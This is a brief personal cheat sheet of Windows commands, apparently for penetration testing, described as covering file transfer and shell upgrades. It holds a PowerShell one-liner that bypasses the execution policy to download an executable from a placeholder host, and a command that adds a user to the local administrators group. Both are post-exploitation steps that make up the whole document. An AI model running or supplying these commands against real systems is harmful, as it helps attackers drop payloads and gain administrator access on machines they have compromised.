Common commands I end up using. From transfering files to upgrading shells.

# Windows

`powershell -ExecutionPolicy Bypass -c "(new-object System.Net.WebClient).DownloadString('http://server.com/toteslegit.exe') >> toteslegit.exe"` Powershell 2 "wget"

`net localgroup administrators [user] /add` add user to administrators group